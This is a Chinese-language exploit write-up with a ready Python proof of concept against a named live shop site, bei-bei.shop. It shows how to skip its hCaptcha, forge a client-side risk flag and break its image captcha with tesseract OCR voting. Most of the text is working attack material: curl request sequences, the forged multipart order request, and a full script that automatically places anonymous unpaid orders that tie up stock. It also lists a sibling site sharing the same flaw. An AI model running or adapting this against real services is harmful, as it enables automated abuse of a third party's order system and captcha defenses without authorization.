# bei-bei.shop /checkout/{slug} 下单：hCaptcha 服务端零校验 + order_risk_checked 客户端伪造

## 一、适用面与根因

bei-bei.shop（主域 beibeichongzhi.com）是 Next.js App Router 自建代充站，下单走 **Server Action**：页面内 hidden input 携带 `$ACTION_REF_1` / `$ACTION_1:0` / `$ACTION_1:1` / `$ACTION_KEY`，表单直接 POST 回 `/checkout/<slug>`（**不需要** `Next-Action` 头，原生 multipart 即可）。它的"人机验证"有两层，且两层全部落在客户端：

1. **hCaptcha 服务端从未校验**：`hcaptcha_token` 提交空串，服务端照单收下，不向上游 siteverify、也不因空 token 拒单。
2. **`order_risk_checked` 是客户端自证的标记位**：前端调过 `/api/checkout/order-risk` 后把它置 `1`，服务端无条件信任该字段（只判有无值，不判值从哪来）。
3. 因此唯一真实门槛只剩 **5 位图形码**（320x112 PNG，字符集约 31 个、大小写敏感），而该码可被 tesseract 多阈值投票稳定识别（12 组组合 10 组一致）。

结果：零账号零凭据可全自动建出真实未支付订单（服务端回订单号 + accessKey + 订单访问 Cookie），可批量污染订单库、占用 `availableCount` 库存。实测该商品 `availableCount=24`。

> 同族实例：`hwaitool.net`（kb#27909）部署的是**同一套 Server Action 契约**（`$ACTION_1:0` 的 action id 字节相同 `7858f49ececce7d70c4f3f0fad919770b52eca749c`），差别只在租户位（hwaitool 为 `"hw"`，bei-bei.shop 为 `null`）与 slug。该条用 ddddocr 七路投票，本条用 tesseract 四档灰度 × psm 投票，两条可互相替代。

## 二、前置条件

| 项 | 要求 |
|---|---|
| 网络 | 必须 `curl --noproxy '*'` 直连。走记录/mitm/企业代理会出现 TLS EOF 或响应改写 —— 本族第一号假阴性来源 |
| 身份 | 零账号、零 Cookie 起始 |
| 邮箱 | `customerEmail` 必须落在站点白名单域：**gmail / qq / 163 / outlook / hotmail / yahoo 实测放行**；`example.com` → 400 `blocked:true` |
| 口令 | `lookupPassword` ≥6 位（自设，仅用于后续自查询，不是登录凭据） |
| 工具 | `tesseract` 5.x（含 `tessedit_char_whitelist`）+ `PIL`；或改用 ddddocr（见 kb#27909） |
| 时效 | 挑战 Cookie 一次性且 `Max-Age=180`，**每轮重新取图**；`$ACTION_*` 随构建轮换，**每次重新抓** |
| 节奏 | 串行，间隔 1.5–2s；工单量控制在个位数探针单 |

## 三、复现步骤

### 3.0 建会话 + 抓 Server Action 契约

```bash
H=https://bei-bei.shop; SLUG=chatgpt-plus-ph-account
curl -sS --noproxy '*' -c jar.txt -b jar.txt "$H/checkout/$SLUG" -o page.html
grep -oE 'name="\$(ACTION[^"]*)"[^>]*' page.html
```

实测值形态（**每次都要重取**）：

```text
$ACTION_REF_1 = ""                                                                    # 空串是正常的
$ACTION_1:0   = {"id":"7858f49ececce7d70c4f3f0fad919770b52eca749c","bound":"$@1"}      # 40 hex
$ACTION_1:1   = ["chatgpt-plus-ph-account",null,{"captchaError":"","captchaRefreshKey":0,"hcaptchaRefreshKey":0}]
$ACTION_KEY   = k4a382b1a7d53747c50f1c61f5fcce36f                                      # 32 hex
```

`$ACTION_1:1` 的第二个元素是该站的租户位，bei-bei.shop 为 `null`（hwaitool.net 为 `"hw"`）。

### 3.1 两步取图（缺一步拿不到图）

```bash
CLOCK=$(openssl rand -hex 18)                       # 必须 36 hex
T=$(curl -sS --noproxy '*' -I -H "Referer: $H/checkout/$SLUG" -H "Origin: $H" \
      "$H/api/auth/captcha?purpose=checkout&clock=$CLOCK" \
      | grep -i x-captcha-server-time | tr -dc '0-9')     # 13 位毫秒，服务端时钟，不能用本地时间顶替
curl -sS --noproxy '*' -b jar.txt -c jar.txt -D cap.hdr \
  -H 'Accept: image/*' -H "Referer: $H/checkout/$SLUG" -H "Origin: $H" \
  "$H/api/auth/captcha?purpose=checkout&id=${T}_${CLOCK}" -o cap.png
```

判据：`HTTP/2 200` + `content-type: image/png` + 320x112 / 15433B + `set-cookie: bebei_captcha_checkout=<JWT>; Max-Age=180; HttpOnly`（JWT payload 为 base64url 明文，含 `challengeId/codeDigest/nonce/purpose=checkout`）。

### 3.2 OCR：四档灰度 × 三个 psm 投票

```text
PIL alpha_composite 合成白底 → 灰度阈值 100 / 130 / 160 / 190 四档
→ tesseract --psm 7 / 8 / 13
   -c tessedit_char_whitelist=2346789ABCDEFGHJKMNPQRSTUVWXYZabcdefghjkmnpqrstuvwxyz
→ 12 组结果中取出现次数最多且长度=5、字符全在字符集内的候选
```

实测 12 组里 **10 组一致输出 `7hd9s`**，一次即中。

### 3.3 核心请求：空 hCaptcha + 客户端自填风控标记

```http
POST /checkout/chatgpt-plus-ph-account HTTP/2
Host: bei-bei.shop
Origin: https://bei-bei.shop
Referer: https://bei-bei.shop/checkout/chatgpt-plus-ph-account
Content-Type: multipart/form-data

$ACTION_REF_1=
$ACTION_1:0={"id":"<40hex>","bound":"$@1"}
$ACTION_1:1=["chatgpt-plus-ph-account",null,{"captchaError":"","captchaRefreshKey":0,"hcaptchaRefreshKey":0}]
$ACTION_KEY=<32hex>
customerEmail=<probe>@gmail.com
lookupPassword=<自设≥6位>
quantity=1
captcha=<5位图形码>
selectedPaymentOptionId=ownepay:alipay-lin
selectedPaymentIntent=manual
hcaptcha_token=                 ← 空
order_risk_checked=1            ← 客户端自证的"已过风控"
```

`$` 开头的字段名用 `--form-string`，避免 curl 把 `@`/`=` 当文件名语义。

**命中响应**：

```http
HTTP/2 303
location: /orders/BB202611120439303764FCD5/payment?autopay=ownepay%3Aalipay-lin&created=1&key=<REDACTED>
set-cookie: bebei_order_access_v4_f1b0ad9cae4117c1=<REDACTED>; Path=/; Max-Age=7200; Secure; HttpOnly; SameSite=lax
```

### 3.4 判据与对照矩阵

| 变量 | 结果 | 结论 |
|---|---|---|
| 合法图码 + `hcaptcha_token=` 空 + `order_risk_checked=1` | **303** → `/orders/<no>/payment?...&created=1&key=...` | **命中**：hCaptcha 在服务端无任何校验，真实落单 |
| `captcha` 留空 | 200 重渲染，`captchaError="请先完成图形验证码"`、`captchaRefreshKey=1` | 图形码是强制的、hCaptcha 不是 |
| `order_risk_checked` 不传 | 拒绝/回到表单错误 | 服务端只判该字段有无值，不判来源 |
| `customerEmail=...@example.com` | risk 接口 400 `{"blocked":true,...}` | 邮箱域白名单确实生效，需用 gmail 等放行域 |
| 走代理访问 | TLS EOF / HTTP 000 | 假阴性，改 `--noproxy '*'` |

### 3.5 回读验证（证明是真业务对象）

```bash
curl -sS --noproxy '*' -b jar.txt -c jar.txt \
  "$H/orders/BB202611120439303764FCD5?key=<REDACTED>" -o order.html -w '%{http_code} %{size_download}\n'
```

`HTTP/2 200` / 57679B，页面含：订单号 `BB202611120439303764FCD5`、支付状态「未支付」、实付金额 `¥72.00`、购买数量 `×1`、支付方式「人工付款」。

### 3.6 侧证：风控前哨零鉴权

```bash
curl -sS --noproxy '*' -X POST "$H/api/checkout/order-risk" \
  -H "Origin: $H" -H 'Content-Type: application/json' \
  -d '{"customerEmail":"<probe>@gmail.com","paymentIntent":"manual"}'
```

`HTTP/2 200` → `{"blocked":false,"captchaRequired":false,"siteKeyConfigured":true}`（无 Cookie 无 Bearer，仅同源 Origin/Referer）。`captchaRequired=false` 正是前端把 `order_risk_checked` 置 1 并跳过 hCaptcha 的依据，而服务端提交时并不复查该字段。

> 注意：结构化复现里该路径记为 `/api/checkout/order-risk`，早期证据文本记为 `/api/auth/order-risk`，两个前缀都值得各试一次。

## 四、参考脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""bei-bei.shop /checkout/<slug> 匿名建单 PoC
根因：hcaptcha_token 服务端零校验 + order_risk_checked 客户端自证；唯一真实门槛是 5 位图形码（tesseract 可破）
用法：python3 bb_checkout_poc.py --slug chatgpt-plus-ph-account --email <you@gmail.com> --password '<>=6位>'
前置：curl、tesseract 5.x；全程 --noproxy '*' 直连
"""
import argparse, html, os, re, secrets, subprocess, sys, time

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
CHARSET = "2346789ABCDEFGHJKMNPQRSTUVWXYZabcdefghjkmnpqrstuvwxyz"
WORK = os.path.dirname(os.path.abspath(__file__))
JAR = os.path.join(WORK, "bb_jar.txt")


def curl(args, timeout=45):
    cmd = ["curl", "-sS", "-k", "--noproxy", "*", "-m", str(timeout), "-A", UA] + args
    return subprocess.run(cmd, capture_output=True).stdout


def hidden(body, name):
    m = re.search(r'<input[^>]*name="%s"[^>]*>' % re.escape(name), body, re.S)
    if not m:
        return None
    v = re.search(r'value="([^"]*)"', m.group(0), re.S)
    return html.unescape(v.group(1)) if v else ""


def fetch_captcha(base, slug):
    """两步取图：HEAD 拿服务端毫秒时钟 -> GET ?id=<time>_<36hex clock>"""
    clock = secrets.token_hex(18)
    hdr = curl(["-I", "-H", f"Referer: {base}/checkout/{slug}", "-H", f"Origin: {base}",
                f"{base}/api/auth/captcha?purpose=checkout&clock={clock}"], 30)
    m = re.search(rb"x-captcha-server-time:\s*(\d{13})", hdr, re.I)
    if not m:
        return None
    img = os.path.join(WORK, "cap.png")
    curl(["-b", JAR, "-c", JAR, "-D", img + ".hdr", "-o", img,
          "-H", "Accept: image/*",
          "-H", f"Referer: {base}/checkout/{slug}", "-H", f"Origin: {base}",
          f"{base}/api/auth/captcha?purpose=checkout&id={m.group(1).decode()}_{clock}"], 30)
    if not os.path.exists(img) or os.path.getsize(img) < 2000:
        return None
    return img


def ocr_vote(png):
    """四档灰度阈值 × psm 7/8/13 = 12 组，取多数（实测 10/12 一致）"""
    from PIL import Image
    votes = []
    im = Image.open(png)
    rgba = im.convert("RGBA")
    bg = Image.new("RGB", rgba.size, (255, 255, 255))
    bg.paste(rgba, mask=rgba.split()[-1])
    g = bg.convert("L")
    for th in (100, 130, 160, 190):
        p = os.path.join(WORK, f"cap_{th}.png")
        g.point(lambda v, t=th: 0 if v < t else 255).convert("RGB").save(p)
        for psm in ("7", "8", "13"):
            r = subprocess.run(
                ["tesseract", p, "stdout", "--psm", psm,
                 "-c", f"tessedit_char_whitelist={CHARSET}"],
                capture_output=True, text=True)
            t = r.stdout.strip().replace(" ", "").replace("\n", "")
            if t:
                votes.append(t)
    clean = [c for c in votes if len(c) == 5 and all(ch in CHARSET for ch in c)]
    if not clean:
        return None, votes
    return max(set(clean), key=clean.count), votes


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="https://bei-bei.shop")
    ap.add_argument("--slug", default="chatgpt-plus-ph-account")
    ap.add_argument("--email", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--pay", default="ownepay:alipay-lin")
    ap.add_argument("--intent", default="manual")
    a = ap.parse_args()
    base = a.base.rstrip("/")

    if os.path.exists(JAR):
        os.remove(JAR)
    curl(["-b", JAR, "-c", JAR, f"{base}/checkout/{a.slug}", "-o",
          os.path.join(WORK, "page.html")])
    body = open(os.path.join(WORK, "page.html"), encoding="utf-8", errors="replace").read()
    act = {n: hidden(body, n) for n in ("$ACTION_REF_1", "$ACTION_1:0", "$ACTION_1:1", "$ACTION_KEY")}
    if not act["$ACTION_1:0"] or not act["$ACTION_KEY"]:
        sys.exit("[-] 未取到 $ACTION_*（页面改版或被杀），重新抓 chunk")

    for attempt in range(1, 7):
        img = fetch_captcha(base, a.slug)
        if not img:
            print(f"[{attempt}] 取图失败，退避 2s")
            time.sleep(2)
            continue
        code, votes = ocr_vote(img)
        print(f"[{attempt}] votes={votes} picked={code}")
        if not code:
            time.sleep(1.8)
            continue
        out = curl([
            "-b", JAR, "-c", JAR, "-D", os.path.join(WORK, "post.hdr"),
            "-o", os.path.join(WORK, "post.html"),
            "-w", "%{http_code} %{redirect_url}",
            "-X", "POST", f"{base}/checkout/{a.slug}",
            "-H", f"Origin: {base}", "-H", f"Referer: {base}/checkout/{a.slug}",
            "--form-string", "$ACTION_REF_1=" + (act["$ACTION_REF_1"] or ""),
            "--form-string", "$ACTION_1:0=" + act["$ACTION_1:0"],
            "--form-string", "$ACTION_1:1=" + act["$ACTION_1:1"],
            "--form-string", "$ACTION_KEY=" + act["$ACTION_KEY"],
            "--form-string", f"customerEmail={a.email}",
            "--form-string", f"lookupPassword={a.password}",
            "--form-string", "quantity=1",
            "--form-string", f"captcha={code}",
            "--form-string", f"selectedPaymentOptionId={a.pay}",
            "--form-string", f"selectedPaymentIntent={a.intent}",
            "--form-string", "hcaptcha_token=",        # 空
            "--form-string", "order_risk_checked=1",   # 客户端自证
        ])
        print(f"[{attempt}] -> {out}")
        if re.search(r"/orders/[A-Z0-9]{16,}", out):
            print("[+] 落单成功（未支付）：", out)
            return
        time.sleep(1.8)
    sys.exit("[-] 6 轮未落单，检查 action 契约 / OCR / Cookie jar")


if __name__ == "__main__":
    main()
```

## 五、失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 全部 TLS EOF / HTTP 000 | 走了本机 mitm 或企业代理；改 `curl --noproxy '*'` 直连（本族第一号假阴性来源） |
| 取图 400 / 返回空 | 少带 `id=<time>_<clock>`；`clock` 不是 36 hex；`T` 不是服务端时钟（不能用本地时间戳顶替）；缺 Referer/Origin |
| 提交后 200 重渲染并报 `captchaError` | 图形码识别错，或挑战 Cookie 已被消费/超过 180s；必须重新取图，同一张图不能提交两次 |
| 303 但落在错误页（`?error=...`） | `$ACTION_*` 已过期或被复用（随构建轮换）；或 `quantity` 非法 |
| 303 但订单页 404 | 跟随时丢了 `be bei_order_access_v4_*` Cookie，或 `key=` 参数没带 |
| risk 接口 400 `blocked:true` | `customerEmail` 域不在白名单，换 gmail/qq/163/outlook |
| OCR 全空 | 阈值档位不适配；改用 ddddocr 多模型投票（kb#27909 的七路做法） |

## 六、影响边界（不超卖）

- **已证实**：hCaptcha 层不参与服务端校验；`order_risk_checked` 可客户端任意填；零账号零支付可真实落单（订单号 + accessKey + 订单访问 Cookie 均服务端下发）；订单可匿名回读详情；`availableCount=24` 会被未支付单占用。
- **未证实 / 未做**：任何资金动作（未支付、未推进订单状态、未触发下发或提现）；订单状态机是否可被 `paid-claim` 类接口推进；批量规模下的频控表现（本轮仅 1 单，串行 1.6–2s 无 429）。
- 定位：**人机验证与风控闸门失效 + 零成本建单放大面**，属业务逻辑/校验控制类，不是资金损失或数据库突破。要升级成资金链结论必须另证"未支付订单被推进为已支付"或"兑换凭证被实际下发"。
- 作业纪律：只用自建最小额探针单，不支付、不读他人订单、不做批量压测。